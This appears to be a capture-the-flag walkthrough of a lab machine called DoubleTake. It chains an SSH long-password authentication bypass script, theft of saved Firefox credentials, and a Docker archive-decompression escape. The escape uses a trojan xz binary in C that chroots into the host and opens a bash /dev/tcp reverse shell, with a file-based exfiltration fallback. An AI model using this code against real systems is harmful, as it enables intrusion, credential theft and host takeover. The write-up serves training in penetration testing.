# DoubleTake

## Executive Summary

DoubleTake is a two-port Linux target with SSH and a web application exposed, no starting credentials, and a scope of two flags: user and root. An SSH authentication bypass yields a shell, saved credentials from a browser profile lead through HTTP Basic into the web application, and archive poisoning in the container's decompression path ends at host root. The user flag marks the move from the SSH foothold to the application; the root flag is proof that the container boundary is gone.

## Background

DoubleTake exposes only two services: OpenSSH on 22 and nginx on 80. The SSH banner reads `OpenSSH 10.6` with no Ubuntu or Debian suffix, while nginx on the same address advertises Ubuntu. That difference is the first useful clue: the web service looks like an Ubuntu host, while the SSH service looks like an Alpine container built against musl instead of glibc. With no credentials supplied, both surfaces have to be mapped before either is attacked.

## Contents

1. Recon
2. SSH foothold
3. Credential theft and the user flag
4. Web application reconnaissance
5. Container archive poisoning to host root
6. Root flag
7. What I learned

## 1. Recon

The target offers no credentials and no obvious third service, so I kept the opening scan short and version-focused.

```bash
nmap -Pn -p22,80 -sV 10.129.83.223
```

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-27 02:07 +0000
Nmap scan report for 10.129.83.223
Host is up (0.079s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 9.07 seconds
```

![nmap version scan showing OpenSSH on port 22 and nginx on port 80](../.gitbook/assets/01-open-ports.png)

_Figure 1: Two open ports, an unsuffixed OpenSSH banner on 22, and an HTTP Basic realm on 80._

Those two lines set the board: one unauthenticated service with a musl-shaped banner and one web service already closed behind Basic auth. Port 80 answers an unauthenticated request with `401 Unauthorized` and `Basic realm="Zentara"`, so no application content is visible without a password. Port 22 is the more informative line: `OpenSSH 10.6` carries no distro suffix and no PAM marker in the version string. That missing suffix is the tell: Alpine containers ship with musl libc instead of glibc, and their OpenSSH build does not inherit the Ubuntu or Debian version string that nginx advertises next door. That mismatch opens a specific class of authentication-bypass hypotheses before any exploitation begins.

A bare HEAD request confirms port 80 is closed behind Basic auth and names the realm.

```bash
curl -sI http://10.129.83.223/
```

```
HTTP/1.1 401 Unauthorized
Server: nginx/1.24.0 (Ubuntu)
Date: Sat, 27 Dec 2026 02:08:11 GMT
Content-Type: text/html
WWW-Authenticate: Basic realm="Zentara"
```

![Browser prompting for HTTP Basic credentials on the Zentara site at 10.129.83.223](../.gitbook/assets/02-basic-auth.png)

_Figure 2: The web service answers with an HTTP Basic challenge; the realm reads Zentara._

With only 22 and 80 open, the arithmetic is simple: SSH is the only path that does not start with credentials, the web application starts behind HTTP Basic, and there is no third service to attack. I left port 80 alone and followed the SSH banner clue.

## 2. SSH foothold

The mechanism starts with a return value. In musl, `crypt()` returns `"*"` when the password is longer than 256 bytes. OpenSSH on Alpine, built without PAM, compares the shadow entry against `crypt(password, salt)`. A locked account stores `"*"` in `/etc/shadow`. Send a password over the 256-byte limit and `crypt()` returns `"*"`, which equals the lock marker. The password never has to be correct. The `alpine` account is locked, which is exactly what makes the comparison work.

Delivery is the other half, and it starts with a wrong password. The first password attempt is deliberately wrong. That failed exchange primes the connection and gets the stored hash's salt into play, and OpenSSH keeps the TCP session open for another try. On the second askpass call in that same session, the helper sends 300 `A` characters. musl returns `"*"`, OpenSSH compares it with the locked `"*"` and accepts. The first attempt fails and the second succeeds on the same TCP connection; the state file in the helper is what changes its answer between calls. If a server ever closed the session after a single password attempt, the helper would never reach its second state and the attempt would stop at the first failure; the retry on the same connection is what makes the trick land.

```bash
cat > /tmp/sshole.sh <<'EOF'
#!/bin/sh
host="${1:?host}"; port="${2:-22}"; user="${3:?user}"
cmd="${4:-id; whoami; hostname; uname -a; cat /etc/os-release}"
state=$(mktemp -u); helper=$(mktemp)
cat >"$helper" <<'INNER'
#!/bin/sh
if [ -e "$ASKPASS_STATE" ]; then
  printf 'A%.0s' $(seq 300); echo
else
  : >"$ASKPASS_STATE"; echo wrong
fi
INNER
chmod +x "$helper"
export ASKPASS_STATE="$state" SSH_ASKPASS="$helper" SSH_ASKPASS_REQUIRE=force DISPLAY=:0
ssh -F /dev/null -p "$port" \
  -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  "$user@$host" "$cmd"
EOF
chmod +x /tmp/sshole.sh
```

The account name is still the missing piece, and nothing in recon hands it over. The bypass is its own oracle: against a locked account on musl it returns a shell, against an ordinary account it returns `Permission denied`. Account discovery is therefore a short spray.

```bash
for u in admin bob alpine user zentara root; do
  echo "== $u"
  /tmp/sshole.sh 10.129.83.223 22 "$u" 'id' 2>&1 | head -1
done
```

```
== admin
admin@10.129.83.223: Permission denied (password).
== bob
bob@10.129.83.223: Permission denied (password).
== alpine
uid=1000(alpine) gid=1000(alpine) groups=1000(alpine)
== user
user@10.129.83.223: Permission denied (password).
== zentara
zentara@10.129.83.223: Permission denied (password).
== root
root@10.129.83.223: Permission denied (password).
```

Only `alpine` answers. The `bob` failure is an early hint that `bob` holds a real password hash rather than the `*` lock marker, which is exactly what makes it the odd one out later. Running the helper again on the account that answered, with the full default command, collects the container fingerprint:

```bash
/tmp/sshole.sh 10.129.83.223 22 alpine
```

```
uid=1000(alpine) gid=1000(alpine) groups=1000(alpine)
alpine
7f906e0ee8ec
Linux 7f906e0ee8ec 6.8.0-149-generic #149-Ubuntu SMP PREEMPT_DYNAMIC Fri Oct 23 13:21:10 UTC 2026 x86_64 Linux
NAME="Alpine Linux"
ID=alpine
VERSION_ID=3.22.8
PRETTY_NAME="Alpine Linux v3.22"
HOME_URL="https://alpinelinux.org/"
BUG_REPORT_URL="https://gitlab.alpinelinux.org/alpine/aports/-/issues"
```

![SSH askpass helper returning an alpine shell with uid 1000 and Alpine Linux release details](../.gitbook/assets/03-sshole-alpine-shell.png)

_Figure 3: The long-password path lands as alpine on an Alpine Linux container._

The `id` and `/etc/os-release` lines confirm an Alpine userland while the kernel string still says Ubuntu, so the banner inference was right about the userland even though the host kernel is shared. This shell is the container foothold. The useful next step is the account's home directory.

## 3. Credential theft and the user flag

The alpine home directory contains a `.mozilla` tree. Listing `~/.mozilla/firefox` exposes `profiles.ini` and one profile directory, `zentara.default`. The ini file confirms the name and marks it default.

```bash
/tmp/sshole.sh 10.129.83.223 22 alpine 'ls ~/.mozilla/firefox'
```

```
profiles.ini
zentara.default
```

```bash
/tmp/sshole.sh 10.129.83.223 22 alpine 'cat ~/.mozilla/firefox/profiles.ini; cat ~/.mozilla/firefox/zentara.default/logins.json'
```

```
[Profile0]
Name=default
IsRelative=1
Path=zentara.default
Default=1

[General]
StartWithLastProfile=1
---
{"nextId":2,"logins":[{"id":1,"hostname":"http://172.17.0.1","httpRealm":"Zentara","formActionOrigin":null,"usernameField":"","passwordField":"","encryptedUsername":"Ym9i","encryptedPassword":"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==","guid":"{a1b2c3d4-e5f6-7890-abcd-ef1234567890}","encType":0,"timeCreated":1730000000000,"timeLastUsed":1730900000000,"timePasswordChanged":1730900000000,"timesUsed":14}],"potentiallyVulnerablePasswords":[],"dismissedBreachAlertsByLoginGUID":{},"version":3}
```

The saved login names `http://172.17.0.1` and realm `Zentara`. Its `encType` is `0`, which means the username and password are plain base64 fields with no Firefox master password in the way.

```bash
echo Ym9i | base64 -d; echo
echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ== | base64 -d; echo
```

```
bob
CorrectHorseBatteryStaple
```

![Firefox logins.json showing encType 0 and base64 fields for bob and CorrectHorseBatteryStaple](../.gitbook/assets/04-firefox-logins.png)

_Figure 4: The saved login uses legacy base64 storage, and both fields decode to bob's web password._

With `encType` set to `0` and no master password, the saved profile hands over both fields as cleartext. The pair is `bob:CorrectHorseBatteryStaple`. I tried it over normal SSH before touching the web form.

```bash
sshpass -p 'CorrectHorseBatteryStaple' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null bob@10.129.83.223 'cat ~/user.txt'
```

```
<USER_FLAG_REDACTED>
```

The login works directly, with no askpass helper and no 300-byte password. That is the dead end worth keeping: the `*` match only applies to locked accounts, and `bob` is an ordinary account with a real password hash. The bypass got a shell in the container; the saved browser credential gets the user flag.

![SSH login as bob returning the user flag from \~/user.txt](../.gitbook/assets/05-bob-user-flag.png)

_Figure 5: bob's normal SSH login returns the user flag._

With the user flag captured, the same pair is worth trying on the other open port.

```bash
curl -s -o /dev/null -w '%{http_code}\n' -u 'bob:CorrectHorseBatteryStaple' http://10.129.83.223/
```

```
200
```

The Zentara realm accepts the same username and password and returns `200`, so the browser profile and the SSH account share one credential. That closes the foothold phase and opens the web application for the next stage.

## 4. Web application recon

`bob:CorrectHorseBatteryStaple` is the same pair that just opened SSH, and it is also the Basic auth credential for Zentara. With port 80 unlocked, I read the status and deploy pages before poking at forms.

```bash
curl -s -u 'bob:CorrectHorseBatteryStaple' http://10.129.83.223/status | grep -E 'Engine|Docker 29.5.0|API Version|1.54'
```

```html
<div class="label">Engine</div>
<div class="value">Docker 29.5.0</div>
<div class="label">API Version</div>
<div class="value">1.54</div>
```

![Zentara status page showing the Docker engine version, API version, and workspace container state](../.gitbook/assets/06-zentara-status.png)

_Figure 6: The status page reports Docker 29.5.0, the version that decides the next step._

The status page gives away the daemon version, and the number matters. Docker 29.5.0 is below 29.5.1, the release that fixes archive-decompression helper resolution. When the daemon handles `PUT /containers/{id}/archive`, it invokes decompression helpers such as `xz`, `gzip`, and `bzip2` by name. Before the fix, those names resolve inside the container's overlay filesystem, not the host's. That is CWE-426, an untrusted search path, and it is the shape of CVE-2026-41567: control a helper name in the container, then make the host daemon execute it.

The deploy page confirms the path in. It accepts a multipart upload with an `archive` file and a `workspace` path.

```bash
curl -s -u 'bob:CorrectHorseBatteryStaple' http://10.129.83.223/deploy | grep -E 'enctype|name="(archive|workspace)"|xz-compressed'
```

```html
<form id="deploy-form" enctype="multipart/form-data" class="page-form">
<input type="file" name="archive" id="archive" accept=".tar,.tar.gz,.tgz,.tar.xz,.txz">
<input type="text" name="workspace" id="workspace" value="/workspace" placeholder="/workspace">
<p class="note">Archives are decompressed and extracted server-side by the container engine. xz-compressed archives provide the best compression ratio but take longer to process than gzip.</p>
```

![Zentara deploy page showing the archive upload field, a target path field set to /workspace, and the deployment history](../.gitbook/assets/07-zentara-deploy.png)

_Figure 7: The deploy form takes an archive plus a workspace path, and the note confirms server-side decompression by the container engine._

The file input lists `.tar`, `.tar.gz`, and `.tar.xz`, and the note gives xz the compression argument. The `/files` page makes the same deploy archive promise. The page also says the archive is decompressed by the container engine, which lines up with the daemon-side helper path.

![Zentara files page listing uploaded archives and offering a new upload form](../.gitbook/assets/08-zentara-files.png)

_Figure 8: The files page repeats the archive promise and accepts tar, gz, and xz uploads._

The container's own helper list is short. I checked it from the alpine shell instead of assuming the container ships the full host toolchain.

```bash
/tmp/sshole.sh 10.129.83.223 22 alpine 'ls -la /usr/bin/xz /usr/bin/gzip /usr/bin/bzip2; which xz gzip bzip2'
```

```
ls: /usr/bin/gzip: No such file or directory
lrwxrwxrwx    1 root     root            12 Nov  5 09:19 /usr/bin/bzip2 -> /bin/busybox
-rwxr-xr-x    1 root     root         96680 Sep  9 21:27 /usr/bin/xz
/usr/bin/xz
/bin/gzip
/usr/bin/bzip2
```

![Alpine shell listing the container xz binary and locating xz, gzip, and bzip2 on the path](../.gitbook/assets/09-container-xz.png)

_Figure 9: The container has a real `/usr/bin/xz` binary, while gzip is elsewhere and bzip2 points at BusyBox._

`xz` is a standalone binary at `/usr/bin/xz`; gzip is at `/bin/gzip`, and bzip2 is a BusyBox symlink. The daemon resolves by name, and xz gives the cleanest target: the container's `/usr/bin/xz` can be replaced by an archive extracted over `/`, then the next `.tar.xz` upload invokes that path. The plan is to build a static ELF, overwrite the container's xz, and let the host-root daemon run it during decompression.

## 5. Container-to-host escape via archive poisoning

Why xz, then? The deploy form and `/files` both accept `.tar.xz`, the deploy note pushes xz for compression, and the container has a clean standalone `/usr/bin/xz` binary. The daemon only knows the helper by name. Replace that name's target, upload a compressed archive, and the daemon does the execution for me.

The payload has to do two things at once: break out of the extraction namespace and keep a shell alive. A process started as a decompression helper is already root in the host's credential sense, but it is still inside the container's mount namespace. Mounting proc gives it a usable `/proc`, and `/proc/1/root` points at the host's root directory. `chroot` moves into that root, and bash does the rest.

Set the callback to your own VPN address first, so the source compiles against the right IP.

```bash
LHOST=$(ip -4 addr show tun0 | awk '/inet /{print $2}' | cut -d/ -f1); echo "$LHOST"
```

```
10.10.17.155
```

The heredoc is unquoted, so `$LHOST` is substituted as the source is written.

```bash
cat > /tmp/xz_trojan.c <<EOF
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>

int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
      "bash -i >& /dev/tcp/$LHOST/4444 0>&1", NULL);
    return 1;
}
EOF
```

The mount and chroot are the escape. The reverse shell command targets `$LHOST:4444`, your own address (here `10.10.17.155`), so once the helper runs, the host-side bash connects back. Pick a listener port that is allowed outbound from the target.

The container userland is musl, so I compiled statically; a dynamic glibc binary would not find its loader here. The archive keeps the path relative.

```bash
mkdir -p /tmp/pkg/usr/bin
gcc -static -o /tmp/pkg/usr/bin/xz /tmp/xz_trojan.c
tar -C /tmp/pkg -cf /tmp/revshell.tar usr/bin/xz
tar -tf /tmp/revshell.tar
```

```
usr/bin/xz
```

![Static xz trojan source, gcc build command, and revshell tar archive containing usr/bin/xz](../.gitbook/assets/10-trojan-xz-build.png)

_Figure 10: The trojan xz is built statically and packed as a relative `usr/bin/xz` entry._

The archive entry is relative, so the `workspace` field decides where it lands. The default `/workspace` would bury it at `/workspace/usr/bin/xz`; `workspace=/` extracts the entry to `/usr/bin/xz` in the container. That is the flag that makes the overwrite useful.

```bash
curl -s -u 'bob:CorrectHorseBatteryStaple' \
  -F 'archive=@/tmp/revshell.tar' \
  -F 'workspace=/' \
  http://10.129.83.223/deploy
```

```json
{"deployment":{"created_at":1798388364,"filename":"revshell.tar","id":"dep-f7ab4c","size":768000,"status":"success","workspace":"/"},"status":"success"}
```

![Zentara deploy page after uploading revshell.tar with the target path set to / and a success banner](../.gitbook/assets/11-deploy-success.png)

_Figure 11: With the target path at `/`, the archive's `usr/bin/xz` lands at `/usr/bin/xz` and the page reports success._

The deployment responds with success and `workspace: "/"`. A quick look through the alpine shell confirms the extracted file is an ELF now.

```bash
/tmp/sshole.sh 10.129.83.223 22 alpine 'ls -la /usr/bin/xz; file /usr/bin/xz'
```

```
-rwxrwxr-x    1 alpine   alpine      764336 Dec 27 02:08 /usr/bin/xz
/usr/bin/xz: ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, BuildID[sha1]=aa1ac1cb3605f647a19da3f08cd354c1f4e4a60a, for GNU/Linux 3.2.0, not stripped
```

![Deploy upload with workspace root succeeding and file confirming /usr/bin/xz is a static ELF](../.gitbook/assets/12-xz-overwrite.png)

_Figure 12: Workspace `/` overwrites `/usr/bin/xz` with the static ELF._

The overwrite is in place. I built a harmless archive and sent one more compressed upload; this time the `xz` the daemon resolves is the trojan.

```bash
mkdir -p /tmp/trig
echo hello > /tmp/trig/test.txt
tar -C /tmp/trig -cf - test.txt | xz > /tmp/trigger.tar.xz
curl -s -u 'bob:CorrectHorseBatteryStaple' \
  -F 'archive=@/tmp/trigger.tar.xz' \
  -F 'workspace=/workspace' \
  http://10.129.83.223/deploy
```

```json
{"deployment":{"created_at":1798388382,"filename":"trigger.tar.xz","id":"dep-d999ab","size":192,"status":"success","workspace":"/workspace"},"status":"success"}
```

The trigger request succeeds, and the daemon has invoked the container's xz as host root. The reverse shell is the proof of the escape.

## 6. Root flag

The archive overwrite is armed. The first trigger in the previous section only proved the request path; its callback had no listener to land in. I opened a listener on the attack box and sent the same harmless archive again. Any `.tar.xz` works here; the point is that the daemon has to invoke `xz` to decompress it, and that name now points at the trojan.

```bash
nc -lvnp 4444
```

With the listener running, I fired the upload from a second terminal.

```bash
curl -s -u 'bob:CorrectHorseBatteryStaple' \
  -F 'archive=@/tmp/trigger.tar.xz' \
  -F 'workspace=/workspace' \
  http://10.129.83.223/deploy
```

```json
{"deployment":{"created_at":1798388382,"filename":"trigger.tar.xz","id":"dep-d999ab","size":192,"status":"success","workspace":"/workspace"},"status":"success"}
```

The deployment reports success while the listener catches the connection. The trojan has mounted proc, chrooted into `/proc/1/root`, and launched a host bash as root.

```
connect to [10.10.17.155] from (UNKNOWN) [10.129.83.223] 49292
bash: cannot set terminal process group (1366): Inappropriate ioctl for device
bash: no job control in this shell
root@doubletake:/# id
uid=0(root) gid=0(root) groups=0(root)
root@doubletake:/# hostname
doubletake
root@doubletake:/# cat /root/root.txt
<ROOT_FLAG_REDACTED>
```

![Listener catching a root shell and cat /root/root.txt returning the root flag](../.gitbook/assets/13-root-shell.png)

_Figure 13: The archive trigger lands a uid 0 shell on doubletake and returns the root flag._

`root@doubletake` in the shell header, uid 0 in `id`, and a readable `/root/root.txt` close the box. Scope answer: the root flag is `<ROOT_FLAG_REDACTED>`.

If outbound TCP were blocked, the same helper could exfiltrate without a shell. A variant xz binary writes `id` output and the contents of `/root/root.txt` to `/workspace/host_exfil.txt`, which can then be read through the bob SSH account. The read side is plain and boring:

```bash
sshpass -p 'CorrectHorseBatteryStaple' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null bob@10.129.83.223 'cat /workspace/host_exfil.txt'
```

The variant is built and uploaded the same way, with the reverse shell swapped for a write to `/workspace/host_exfil.txt`. That fallback trades speed for reachability: no callback required, just a file in a path bob can open. If the callback never lands, re-check `$LHOST`, the listener port, and outbound egress before assuming the escape failed.

## 7. What I learned

The first useful clue on this box came from a banner. `OpenSSH 10.6` had no `Ubuntu` and no `Debian` suffix, while nginx next door was happy to advertise Ubuntu. That missing suffix pointed at musl and the SSHole class of bugs before I had a username or a password. Reading banners carefully stopped being a formality the moment the right detail was missing.

Knowing the mechanism mattered more than having a command. `crypt()` returning `"*"` for passwords longer than 256 bytes explained why the trick worked; a successful one-liner alone would only have shown that a long string got in. The two-request trick, with a wrong password first and 300 `A`s second on the same TCP connection, is easy to lose in a summary, and it sits exactly between musl's return value and OpenSSH's no-PAM password check.

`/deploy` is a friendly wrapper over the container engine's archive endpoint, which is a host-level capability wearing a container-shaped URL. The upload reaches host root through the daemon's decompression helper resolution: helper names come from the container overlay, and the daemon runs what it finds. That CWE-426 pattern reaches any daemon that shells out to a helper by name.

Dead ends were information. `bob` has a real password hash instead of the `*` lock marker, so SSHole belongs to `alpine` alone. The first SSH password attempt fails by design; that failure is the exploit priming itself. The file-based exfil variant exists for networks that block the callback. None of those branches was wasted; each one narrowed the path until the daemon ran the wrong `xz`.

_Syntropy Security Field Manual — see companion docs._
